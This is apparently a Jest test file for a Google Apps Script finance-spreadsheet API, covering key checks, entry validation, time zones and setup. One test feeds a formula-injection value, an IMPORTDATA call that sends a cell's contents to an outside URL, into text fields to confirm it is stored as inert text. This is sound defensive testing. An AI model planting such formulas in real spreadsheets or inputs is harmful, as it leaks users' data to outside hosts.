// Runs apps-script/Code.gs (the Apps Script) against an in-memory fake sheet, so the write API can be tested without Google.
import fs from 'fs';
import path from 'path';
import vm from 'vm';
import { normalizeType, isOpeningBalance, parseSheetDate } from './utils/helpers';

const SOURCE = fs.readFileSync(path.join(__dirname, '..', 'apps-script', 'Code.gs'), 'utf8');
const KEY = 'write-key-0123456789abcdef0123456789'; // WRITE_KEY
const READ = 'read-key-0123456789abcdef01234567890';  // READ_KEY

// What Google Sheets stores for a written value: a leading apostrophe marks plain text and is dropped, and text that
// looks like a number becomes one. A leading "=", "+", "-" or "@" counts as a formula here: the worst case, in any spreadsheet app.
// A cell formatted as "Plain text" ("@") keeps every character, the apostrophe too: also the worst case
function stored(v, format) {
  if (typeof v !== 'string' || format === '@') return v;
  if (v.startsWith("'")) return v.slice(1);
  if (/^[=+\-@]/.test(v)) return { formula: v };
  return /^\d+$/.test(v) ? Number(v) : v;
}

// The day and time a clock in `tz` shows at the moment `d`
const clock = (d, tz) => {
  const p = Object.fromEntries(new Intl.DateTimeFormat('en-US', {
    timeZone: tz, hourCycle: 'h23', year: 'numeric', month: '2-digit', day: '2-digit', hour: '2-digit', minute: '2-digit',
  }).formatToParts(d).map(x => [x.type, x.value]));
  return `${p.year}-${p.month}-${p.day} ${p.hour}:${p.minute}`;
};
// The moment a day starts in `tz`: what a date typed into a sheet with that time zone holds
const midnight = (day, tz) => {
  const wanted = Date.parse(`${day}T00:00Z`);
  let t = wanted;
  for (let i = 0; i < 3; i++) t += wanted - Date.parse(`${clock(new Date(t), tz).replace(' ', 'T')}Z`);
  return t;
};
const localZone = () => new Intl.DateTimeFormat().resolvedOptions().timeZone;

// Apps Script's Utilities; `newDate` makes a Date of the script's own realm, so that its instanceof works
const fakeUtilities = (newDate) => ({
  parseDate: (s, tz, format) => { expect(format).toBe('yyyy-MM-dd'); return newDate(midnight(s, tz)); },
  formatDate: (d, tz, format) => { expect(format).toBe('yyyy-MM-dd'); return clock(d, tz).slice(0, 10); },
});

// `zone` is the spreadsheet's time zone, `format` the number format its cells start with
function fakeSheet(rows, { zone = localZone(), format = 'General' } = {}) {
  const data = rows.map(r => r.slice());
  const formats = {};
  const width = () => Math.max(0, ...data.map(r => r.length));
  const range = (row, col, nr = 1, nc = 1) => ({
    getValues: () => Array.from({ length: nr }, (_, i) =>
      Array.from({ length: nc }, (_, j) => (data[row - 1 + i] || [])[col - 1 + j] ?? '')),
    setValues: (vals) => vals.forEach((v, i) => v.forEach((x, j) => {
      while (data.length < row + i) data.push([]);
      data[row - 1 + i][col - 1 + j] = stored(x, formats[[row + i, col + j]] ?? format);
    })),
    setValue: (x) => { while (data.length < row) data.push([]); data[row - 1][col - 1] = stored(x, formats[[row, col]] ?? format); },
    setNumberFormat: (f) => { for (let i = 0; i < nr; i++) for (let j = 0; j < nc; j++) formats[[row + i, col + j]] = f; },
    copyTo: () => {},
  });
  return {
    data,
    getLastRow: () => data.length,
    getLastColumn: width,
    getRange: range,
    getDataRange: () => range(1, 1, data.length, width()),
    getParent: () => ({ getSpreadsheetTimeZone: () => zone }),
  };
}

function load(sheets, { keys = { READ_KEY: READ, WRITE_KEY: KEY }, zone = localZone() } = {}) {
  const book = {
    Records: fakeSheet([['Date', 'Description', 'Name', 'Amount', 'Transaction Type', 'Category', 'Account Name', 'To Account']], { zone }),
    Dropdowns: fakeSheet([
      // duplicate empty "Category", as in the real sheet
      ['Category', 'Bank Accounts', 'Friends', 'Category', 'Credit Category', 'Friend Category', 'Investment Category'],
      ['Rent & Housing', 'MapleBank', 'Alex', '', 'Salary', 'Trip Split', 'SIP'],
      ['Trip', 'BirchCC', 'Sam', '', 'Refund', 'Loan', 'FD'],
    ]),
    ...sheets,
  };
  const ctx = {
    SpreadsheetApp: {
      getActiveSpreadsheet: () => ({ getSheetByName: n => book[n] || null, getSpreadsheetTimeZone: () => zone }),
      CopyPasteType: { PASTE_DATA_VALIDATION: 1, PASTE_FORMAT: 2 },
      flush: () => {},
    },
    Utilities: fakeUtilities(ms => newDate(ms)),
    PropertiesService: { getScriptProperties: () => ({ getProperty: (k) => keys[k] ?? null }) },
    LockService: { getScriptLock: () => ({ tryLock: () => true, releaseLock: () => {} }) },
    ContentService: {
      MimeType: { JSON: 'json' },
      createTextOutput: (t) => ({ setMimeType: () => JSON.parse(t) }),
    },
  };
  vm.createContext(ctx);
  vm.runInContext(SOURCE, ctx);
  const newDate = vm.runInContext('(ms) => new Date(ms)', ctx);
  const post = (fields) => ctx.doPost({ parameter: { key: KEY, ...fields } });
  const get = (params) => ctx.doGet({ parameter: { key: READ, ...params } });
  return { book, post, get, ctx, newDate };
}

const debit = { date: '2026-11-01', description: 'Lunch', amount: '1,250', transactionType: 'Debit', category: 'Trip', accountName: 'MapleBank' };

describe('Code.gs doPost', () => {
  test('appends a row by header name, with real Date and number values', () => {
    const { book, post } = load();
    expect(post(debit)).toEqual({ success: true, row: 2 });
    const [headers, row] = book.Records.data;
    expect(headers.slice(8)).toEqual(['ID', 'Entered At']);
    expect(row[0]).toEqual(new Date(2026, 10, 1));
    expect(row[3]).toBe(1250);
    expect(row[4]).toBe('Debit');
  });

  test('still accepts the MM/dd/yyyy date the current Shortcut sends', () => {
    const { book, post } = load();
    post({ ...debit, date: '11/01/2026' });
    expect(book.Records.data[1][0]).toEqual(new Date(2026, 10, 1));
  });

  test('rejects a wrong key and a missing server key', () => {
    expect(load().ctx.doPost({ parameter: { ...debit, key: 'nope' } }).error).toBe('Unauthorized');
    expect(load({}, { keys: { READ_KEY: READ } }).post(debit).error).toMatch(/not configured/);
    expect(load({}, { keys: { READ_KEY: 'short', WRITE_KEY: KEY } }).post(debit).error).toMatch(/32\+ characters/);
    expect(load({}, { keys: { READ_KEY: KEY, WRITE_KEY: KEY } }).post(debit).error).toMatch(/must be different/);
  });

  test('the read key cannot add rows', () => {
    const { book, ctx } = load();
    expect(ctx.doPost({ parameter: { ...debit, key: READ } }).error).toBe('Unauthorized');
    expect(book.Records.data).toHaveLength(1);
  });

  test('does not block credit card spending (no balance check)', () => {
    expect(load().post({ ...debit, accountName: 'BirchCC', amount: '999999' }).success).toBe(true);
  });

  test.each([
    [{ amount: '-5' }, /positive/],
    [{ amount: 'abc' }, /positive/],
    [{ date: '2026-02-31' }, /Invalid date/],
    [{ transactionType: 'Expense' }, /Invalid transactionType/],
    [{ category: 'Nope' }, /Unknown category/],
    [{ category: '' }, /required for Debit/],
    [{ accountName: 'Nope' }, /Unknown account/],
    [{ accountName: '' }, /accountName/],
    [{ description: ' ' }, /description/],
  ])('rejects %p', (change, msg) => {
    const res = load().post({ ...debit, ...change });
    expect(res.success).toBe(false);
    expect(res.error).toMatch(msg);
  });

  test('each type checks its own category list', () => {
    expect(load().post({ ...debit, transactionType: 'Credit', category: 'Salary' }).success).toBe(true);
    expect(load().post({ ...debit, transactionType: 'Credit', category: 'Trip' }).error)
      .toMatch(/Unknown category "Trip" for Credit. Add it to Dropdowns > Credit Category/);
    expect(load().post({ ...debit, category: 'Salary' }).error).toMatch(/for Debit/);
    const owes = { ...debit, transactionType: 'Owes', name: 'Alex' };
    expect(load().post({ ...owes, category: 'Loan' }).success).toBe(true);
    expect(load().post({ ...owes, transactionType: 'Owed', category: 'Trip Split' }).success).toBe(true);
    expect(load().post({ ...owes, category: 'Trip' }).error).toMatch(/Friend Category/);
  });

  test('Invest uses the Investment Category list and needs an account, except as an opening balance', () => {
    const invest = { ...debit, transactionType: 'Invest', category: 'SIP' };
    expect(load().post(invest).success).toBe(true);
    expect(load().post({ ...invest, category: 'Trip' }).error).toMatch(/Investment Category/);
    expect(load().post({ ...invest, accountName: '' }).error).toMatch(/accountName/);
    expect(load().post({ ...invest, accountName: '', category: 'Opening Balance' }).success).toBe(true);
  });

  test('category is optional for Credit, Owes and Owed', () => {
    expect(load().post({ ...debit, transactionType: 'Credit', category: '' }).success).toBe(true);
    expect(load().post({ ...debit, transactionType: 'Owed', name: 'Alex', category: '' }).success).toBe(true);
  });

  test('Transfer and Settled are saved without a category', () => {
    const { book, post } = load();
    post({ ...debit, transactionType: 'Transfer', toAccount: 'BirchCC', category: 'Trip' });
    post({ ...debit, transactionType: 'Settled', name: 'Alex', category: 'Anything' });
    expect(book.Records.data[1][5]).toBe('');
    expect(book.Records.data[2][5]).toBe('');
  });

  test('Opening Balance is allowed for every type with a category list', () => {
    expect(load().post({ ...debit, transactionType: 'Credit', category: 'Opening Balance' }).success).toBe(true);
    expect(load().post({ ...debit, category: 'Opening Balance' }).success).toBe(true);
  });

  test('transfers need a different, known target account', () => {
    const t = { ...debit, transactionType: 'Transfer', category: '' };
    expect(load().post(t).error).toMatch(/toAccount is required/);
    expect(load().post({ ...t, toAccount: 'MapleBank' }).error).toMatch(/different/);
    expect(load().post({ ...t, toAccount: 'BirchCC' }).success).toBe(true);
  });

  test('old spellings are saved under the new names', () => {
    const { book, post } = load();
    post({ ...debit, transactionType: 'Transferd', toAccount: 'BirchCC' });
    expect(book.Records.data[1][4]).toBe('Transfer');
  });

  test('friend types need a known friend', () => {
    const owes = { ...debit, transactionType: 'Owes', category: '' };
    expect(load().post(owes).error).toMatch(/name is required/);
    expect(load().post({ ...owes, name: 'Stranger' }).error).toMatch(/Unknown friend/);
    expect(load().post({ ...owes, name: 'Alex' }).success).toBe(true);
  });

  test('only Owed needs an account among friend rows, except as an opening balance', () => {
    const opening = { ...debit, transactionType: 'Owed', name: 'Alex', category: 'Opening Balance', accountName: '' };
    expect(load().post(opening).success).toBe(true);
    expect(load().post({ ...opening, category: '' }).error).toMatch(/accountName/);
    expect(load().post({ ...opening, category: '', transactionType: 'Owes' }).success).toBe(true);
    expect(load().post({ ...opening, category: '', transactionType: 'Settled' }).success).toBe(true);
  });

  test('a repeated id is saved once', () => {
    const { book, post } = load();
    expect(post({ ...debit, id: 'abc-1' })).toEqual({ success: true, row: 2 });
    expect(post({ ...debit, id: 'abc-1' })).toEqual({ success: true, duplicate: true, row: 2 });
    expect(book.Records.data).toHaveLength(2);
  });

  test.each(['=IMPORTDATA("https://example.com/?d="&A2)', '+1+1', '-lunch', '@home', "'quoted", '007'])(
    'text fields are stored as typed, never as a formula or number: %s', (text) => {
      const { book, post, get } = load({
        Dropdowns: fakeSheet([
          ['Category', 'Bank Accounts', 'Friends', 'Friend Category'],
          ['', text, text, text],
          ['', 'MapleBank', '', ''],
        ]),
      });
      const owed = { ...debit, description: text, id: text, name: text, transactionType: 'Owed', category: text, accountName: text };
      expect(post(owed)).toEqual({ success: true, row: 2 });
      expect(post({ ...owed, id: 'b', transactionType: 'Transfer', accountName: 'MapleBank', toAccount: text })).toEqual({ success: true, row: 3 });
      const [, first, second] = book.Records.data;
      expect(first.slice(1, 9)).toEqual([text, text, 1250, 'Owed', text, text, '', text]);
      expect(second[7]).toBe(text);
      expect(get({}).Records[0]).toMatchObject({ Description: text, Amount: 1250 });
      expect(post(owed)).toMatchObject({ duplicate: true, row: 2 });
    });

  test('in columns formatted as "Plain text" the apostrophe does not become part of the value', () => {
    const headers = load().book.Records.data;
    const { book, post } = load({ Records: fakeSheet(headers, { format: '@' }) });
    expect(post(debit)).toEqual({ success: true, row: 2 });
    expect(book.Records.data[0].slice(8)).toEqual(['ID', 'Entered At']);
    expect(book.Records.data[1].slice(1, 7)).toEqual(['Lunch', '', 1250, 'Debit', 'Trip', 'MapleBank']);
  });

  test('accepts a JSON body', () => {
    const { ctx } = load();
    const res = ctx.doPost({ parameter: { key: KEY }, postData: { type: 'application/json', contents: JSON.stringify(debit) } });
    expect(res.success).toBe(true);
  });
});

describe('Code.gs doGet', () => {
  test('the write key gets the lists but not the records', () => {
    const { ctx } = load();
    expect(ctx.doGet({ parameter: { key: KEY, action: 'lists' } }).accounts).toEqual(['MapleBank', 'BirchCC']);
    expect(ctx.doGet({ parameter: { key: KEY } }).error).toBe('Unauthorized');
    expect(ctx.doGet({ parameter: { key: READ } }).Records).toEqual([]);
  });

  test('the manifest limits the script to this spreadsheet (plus showing its own dialog)', () => {
    const manifest = JSON.parse(fs.readFileSync(path.join(__dirname, '..', 'apps-script', 'appsscript.json'), 'utf8'));
    expect(manifest.oauthScopes).toEqual([
      'https://www.googleapis.com/auth/spreadsheets.currentonly',
      'https://www.googleapis.com/auth/script.container.ui',
    ]);
    expect(SOURCE).toMatch(/@OnlyCurrentDoc/);
  });

  test('lists come from Dropdowns, ignoring the duplicate empty Category column', () => {
    expect(load().get({ action: 'lists' })).toEqual({
      categories: ['Rent & Housing', 'Trip'],
      categoriesByType: {
        Debit: ['Rent & Housing', 'Trip'],
        Credit: ['Salary', 'Refund'],
        Owes: ['Trip Split', 'Loan'],
        Owed: ['Trip Split', 'Loan'],
        Invest: ['SIP', 'FD'],
      },
      accounts: ['MapleBank', 'BirchCC'],
      friends: ['Alex', 'Sam'],
      types: ['Credit', 'Debit', 'Invest', 'Transfer', 'Owes', 'Owed', 'Settled'],
    });
  });

  test('lists put the most recently used items first', () => {
    const { post, get } = load();
    post({ date: '2026-01-01', description: 'a', amount: '1', transactionType: 'Owes', name: 'Sam', category: 'Loan', accountName: 'MapleBank' });
    post({ date: '2026-01-02', description: 'b', amount: '1', transactionType: 'Transfer', accountName: 'MapleBank', toAccount: 'BirchCC' });
    post({ date: '2026-01-03', description: 'c', amount: '1', transactionType: 'Debit', category: 'Rent & Housing', accountName: 'MapleBank' });
    expect(get({ action: 'lists' })).toMatchObject({
      categories: ['Rent & Housing', 'Trip'],
      accounts: ['MapleBank', 'BirchCC'],
      friends: ['Sam', 'Alex'], // Alex is unused, so it goes after Sam
    });
    post({ date: '2026-01-04', description: 'd', amount: '1', transactionType: 'Debit', category: 'Trip', accountName: 'BirchCC' });
    expect(get({ action: 'lists' })).toMatchObject({ categories: ['Trip', 'Rent & Housing'], accounts: ['BirchCC', 'MapleBank'] });
  });

  test('category recency only counts rows of the matching type', () => {
    const { book, get } = load();
    // an old Credit row that used a Debit category must not move it up the Debit list
    book.Records.data.push(['2026-01-01', 'x', '', 1, 'Credit', 'Trip', 'MapleBank', '']);
    book.Records.data.push(['2026-01-02', 'y', 'Alex', 1, 'Owed', 'Loan', 'MapleBank', '']);
    const lists = get({ action: 'lists' });
    expect(lists.categories).toEqual(['Rent & Housing', 'Trip']);
    expect(lists.categoriesByType.Owes).toEqual(['Loan', 'Trip Split']);
  });

  test('sheet dump keeps the first of two same-named columns', () => {
    expect(load().get({}).Dropdowns[0].Category).toBe('Rent & Housing');
  });
});

describe('dates between the script and a browser in another time zone', () => {
  // Jest gives tests a copy of process.env; only the real one changes the time zone
  const env = vm.runInThisContext('process').env;
  const original = env.TZ;
  const useZone = (tz) => { if (tz === undefined) delete env.TZ; else env.TZ = tz; };
  afterEach(() => useZone(original));

  const zones = ['Asia/Kolkata', 'UTC', 'America/Los_Angeles', 'Pacific/Kiritimati'];
  test.each(zones.flatMap(script => zones.map(browser => [script, browser])))('script in %s, browser in %s', (script, browser) => {
    useZone(script);
    const { post, get } = load();
    post({ ...debit, date: '2026-12-01' });  // the dashboard and the current Shortcut
    post({ ...debit, date: '12/01/2026' });  // an older Shortcut
    const records = get({}).Records;
    expect(records.map(r => r.Date)).toEqual(['2026-12-01', '2026-12-01']);
    expect(records[0]['Entered At']).toMatch(/T.*Z$/); // a moment, not a day
    useZone(browser);
    expect(new Date(2026, 11, 1).getTimezoneOffset()).toBe({ 'Asia/Kolkata': -330, UTC: 0, 'America/Los_Angeles': 480, 'Pacific/Kiritimati': -840 }[browser]);
    records.forEach(r => expect(parseSheetDate(r.Date)).toEqual({ month: 'Dec', day: 1, year: 2026 }));
  });

  test.each([
    ['Asia/Kolkata', 'Asia/Kolkata'], ['Asia/Kolkata', 'Asia/Tokyo'], ['Asia/Kolkata', 'Australia/Sydney'],
    ['Asia/Kolkata', 'Europe/London'], ['Asia/Kolkata', 'America/New_York'], ['America/New_York', 'Asia/Kolkata'],
    ['Pacific/Kiritimati', 'Pacific/Pago_Pago'], // 25 hours apart: "today" is always a different day
  ])('script in %s, spreadsheet in %s', (script, sheet) => {
    useZone(script);
    const { book, post, get, newDate } = load({}, { zone: sheet });
    book.Records.data.push([newDate(midnight('2026-12-01', sheet)), 'typed by hand', '', 5, 'Debit', 'Trip', 'MapleBank', '']);
    post({ ...debit, date: '2026-12-01' });
    post({ ...debit, date: '12/01/2026' });
    const before = clock(new Date(), sheet).slice(0, 10);
    post({ ...debit, date: '' });
    const after = clock(new Date(), sheet).slice(0, 10);
    const today = get({}).Records[3].Date;
    expect([before, after]).toContain(today);
    expect(get({}).Records.map(r => r.Date)).toEqual(['2026-12-01', '2026-12-01', '2026-12-01', today]);
    // what the cells show in the sheet
    expect(book.Records.data.slice(1).map(r => clock(r[0], sheet)))
      .toEqual(['2026-12-01 00:00', '2026-12-01 00:00', '2026-12-01 00:00', `${today} 00:00`]);
  });

  test('a script that has not been updated still works in its own time zone', () => {
    useZone('Asia/Kolkata');
    expect(parseSheetDate('2026-11-30T18:30:00.000Z')).toEqual({ month: 'Dec', day: 1, year: 2026 });
  });
});

describe('type helpers', () => {
  test('old spellings map to new ones', () => {
    expect(normalizeType('Transferd')).toBe('Transfer');
    expect(normalizeType('Setteled')).toBe('Settled');
    expect(normalizeType('Debit')).toBe('Debit');
  });
  test('opening balance rows are recognised by category', () => {
    expect(isOpeningBalance({ Category: 'Opening Balance' })).toBe(true);
    expect(isOpeningBalance({ Category: 'Trip' })).toBe(false);
  });
});

describe('Code.gs setup', () => {
  // A spreadsheet fake that records cell values; formatting calls are accepted and ignored.
  // `ui: false` behaves like running from the editor, where SpreadsheetApp.getUi() throws.
  function loadBook({ props = {}, url = '', tabs = {}, ui = true, zone = localZone() } = {}) {
    const book = {};
    const shown = [];
    const toasts = [];
    const makeSheet = (name, rows = []) => {
      const s = fakeSheet(rows);
      const chain = new Proxy({}, { get: () => () => chain });
      const baseRange = s.getRange;
      s.getRange = (a, ...rest) => {
        if (typeof a === 'string') {
          const m = a.match(/^([A-Z])(\d+)/);
          const r = baseRange(Number(m[2]), m[1].charCodeAt(0) - 64);
          return Object.assign(Object.create(chain), r, { getValue: () => r.getValues()[0][0] });
        }
        return Object.assign(Object.create(chain), baseRange(a, ...rest));
      };
      Object.assign(s, {
        name,
        clear: () => { s.data.length = 0; },
        setFrozenRows: () => {}, setColumnWidth: () => {}, activate: () => {},
        getParent: () => ss,
      });
      book[name] = s;
      return s;
    };
    const ss = {
      getSheetByName: n => book[n] || null,
      insertSheet: n => makeSheet(n),
      getSpreadsheetTimeZone: () => zone,
      getSheets: () => Object.values(book),
      deleteSheet: s => { delete book[s.name]; },
      getRange: () => ({}),
      toast: m => toasts.push(m),
    };
    Object.entries(tabs).forEach(([n, rows]) => makeSheet(n, rows));
    const validation = new Proxy({}, { get: () => () => validation });
    const fakeUi = {
      showModalDialog: (html) => shown.push(html.d),
      alert: () => 'OK',
      Button: { OK: 'OK' },
      ButtonSet: { OK_CANCEL: 1 },
    };
    let uuid = 0;
    const ctx = {
      SpreadsheetApp: {
        getActiveSpreadsheet: () => ss,
        newDataValidation: () => validation,
        getUi: () => { if (!ui) throw new Error('Cannot call SpreadsheetApp.getUi() from this context.'); return fakeUi; },
      },
      HtmlService: {
        createTemplateFromFile: () => {
          const tpl = { evaluate: () => ({ setWidth: () => ({ setHeight: () => ({ d: tpl.d }) }) }) };
          return tpl;
        },
      },
      PropertiesService: { getScriptProperties: () => ({
        getProperty: k => props[k] ?? null,
        setProperties: o => Object.assign(props, o),
      }) },
      Utilities: { ...fakeUtilities(ms => newDate(ms)), getUuid: () => `0000000${++uuid}-aaaa-4bbb-8ccc-dddddddddddd` },
      ScriptApp: { getService: () => ({ getUrl: () => url }) },
    };
    vm.createContext(ctx);
    vm.runInContext(SOURCE, ctx);
    const newDate = vm.runInContext('(ms) => new Date(ms)', ctx);
    return { ctx, book, props, shown, toasts };
  }
  const cell = (sheet, a1) => sheet.getRange(a1).getValue();
  const EXEC = 'https://script.google.com/macros/s/AKfy-abc_123/exec';

  test('creates the tabs and keys, and shows the keys in the dialog but never on the sheet', () => {
    const { ctx, book, props, shown } = loadBook({ tabs: { Sheet1: [] } });
    const result = ctx.setup();
    expect(result.created).toEqual(['Records', 'Dropdowns', 'Instalments']);
    expect(book.Sheet1).toBeUndefined();
    expect(book.Records.data[0]).toContain('Transaction Type');
    expect(Object.prototype.toString.call(book.Records.data[1][0])).toBe('[object Date]'); // a real date, not text
    expect(book.Records.data[1][0].getDate()).toBe(1);
    expect(props.READ_KEY).toHaveLength(64);
    expect(props.WRITE_KEY).toHaveLength(64);
    expect(props.READ_KEY).not.toBe(props.WRITE_KEY);

    const everyCell = Object.values(book).flatMap(sh => sh.data.flat()).map(String).join('\n');
    expect(everyCell).not.toContain(props.READ_KEY);
    expect(everyCell).not.toContain(props.WRITE_KEY);

    expect(shown).toHaveLength(1);
    expect(shown[0]).toMatchObject({ readKey: props.READ_KEY, writeKey: props.WRITE_KEY, keysOk: true, url: '', dashboardLink: '' });
  });

  test('the example rows show their own date in a spreadsheet with another time zone', () => {
    const script = localZone();
    const zone = script === 'Pacific/Kiritimati' ? 'Pacific/Pago_Pago' : 'Pacific/Kiritimati';
    const { ctx, book } = loadBook({ zone });
    ctx.setup();
    expect(book.Records.data.slice(1).map(r => clock(r[0], zone))).toEqual(Array(4).fill('2026-11-01 00:00'));
  });

  test('set-up keeps the Instalments formulas, and its labels and amounts read back unchanged', () => {
    const { ctx, book } = loadBook();
    ctx.setup();
    expect(book.Instalments.data[1]).toEqual(['Health insurance', { formula: '=F2/365' }, { formula: '=F2/12' }, { formula: '=F2/4' }, { formula: '=F2/2' }, 12000]);
    expect(book.Dropdowns.data[1][0]).toBe('Rent & Housing');
    expect(book.Setup.data[6][0]).toBe('1. Tabs and keys');
    expect(book.Records.data[1][3]).toBe(25000);
  });

  test('run from the editor it shows a toast instead of the dialog', () => {
    const { ctx, shown, toasts } = loadBook({ ui: false });
    ctx.setup();
    expect(shown).toHaveLength(0);
    expect(toasts[0]).toMatch(/Connection details/);
  });

  test('the tabs it creates pass the API: the template lists are accepted', () => {
    const { ctx } = loadBook();
    ctx.setup();
    const lists = ctx.readLists_(ctx.SpreadsheetApp.getActiveSpreadsheet());
    expect(ctx.validateEntry_({ description: 'x', amount: '1', transactionType: 'Debit', category: 'Groceries', accountName: 'Bank' }, lists).row).toBeTruthy();
  });

  test('running again keeps existing tabs, keys and a pasted URL', () => {
    const records = [['Date', 'Description'], ['mine', 'row']];
    const keys = { READ_KEY: READ, WRITE_KEY: KEY };
    const { ctx, book, props, shown } = loadBook({ props: keys, tabs: { Records: records } });
    ctx.setup();
    expect(book.Records.data).toEqual(records);
    expect(props).toEqual({ READ_KEY: READ, WRITE_KEY: KEY });
    book.Setup.getRange('B4').setValue(EXEC);
    ctx.setup();
    expect(cell(book.Setup, 'B4')).toBe(EXEC);
    expect(shown[1]).toMatchObject({ url: EXEC, dashboardLink: `${EXEC}?key=${READ}`, shortcutLink: `${EXEC}?key=${KEY}`, testLink: `${EXEC}?key=${KEY}&action=lists` });
  });

  test('only trusts the pasted URL: getUrl() can name a different deployment', () => {
    const other = 'https://script.google.com/macros/s/NOT-THE-DEPLOYMENT/exec';
    const { ctx, book, shown } = loadBook({ url: other });
    ctx.setup();
    expect(cell(book.Setup, 'B4')).toBe('');
    expect(shown[0].url).toBe('');
    ctx.saveWebAppUrl(EXEC);
    ctx.setup();
    expect(cell(book.Setup, 'B4')).toBe(EXEC);
    expect(shown[shown.length - 1].dashboardLink).toBe(`${EXEC}?key=${shown[0].readKey}`);
  });

  test('a new URL replaces the old one', () => {
    const { ctx, book } = loadBook();
    ctx.setup();
    ctx.saveWebAppUrl(EXEC);
    const next = 'https://script.google.com/macros/s/AKfy-new_456/exec';
    expect(ctx.saveWebAppUrl(next).url).toBe(next);
    expect(cell(book.Setup, 'B4')).toBe(next);
  });

  test('the dialog saves a pasted URL, and refuses anything that is not a web app URL', () => {
    const { ctx, book } = loadBook();
    ctx.setup();
    expect(() => ctx.saveWebAppUrl('https://evil.example/macros/s/x/exec')).toThrow(/not a web app URL/);
    expect(() => ctx.saveWebAppUrl('https://script.google.com/macros/s/x/dev')).toThrow(/not a web app URL/);
    expect(ctx.saveWebAppUrl(` ${EXEC} `).url).toBe(EXEC);
    expect(cell(book.Setup, 'B4')).toBe(EXEC);
    const workspace = 'https://script.google.com/a/macros/example.com/s/abc/exec';
    expect(ctx.saveWebAppUrl(workspace).url).toBe(workspace);
  });

  test('replaces weak keys, and New keys replaces good ones', () => {
    const { ctx, props } = loadBook({ props: { READ_KEY: 'short', WRITE_KEY: 'short' } });
    ctx.setup();
    expect(props.READ_KEY).toHaveLength(64);
    const before = props.READ_KEY;
    ctx.newKeys();
    expect(props.READ_KEY).not.toBe(before);
    expect(props.READ_KEY).not.toBe(props.WRITE_KEY);
  });
});
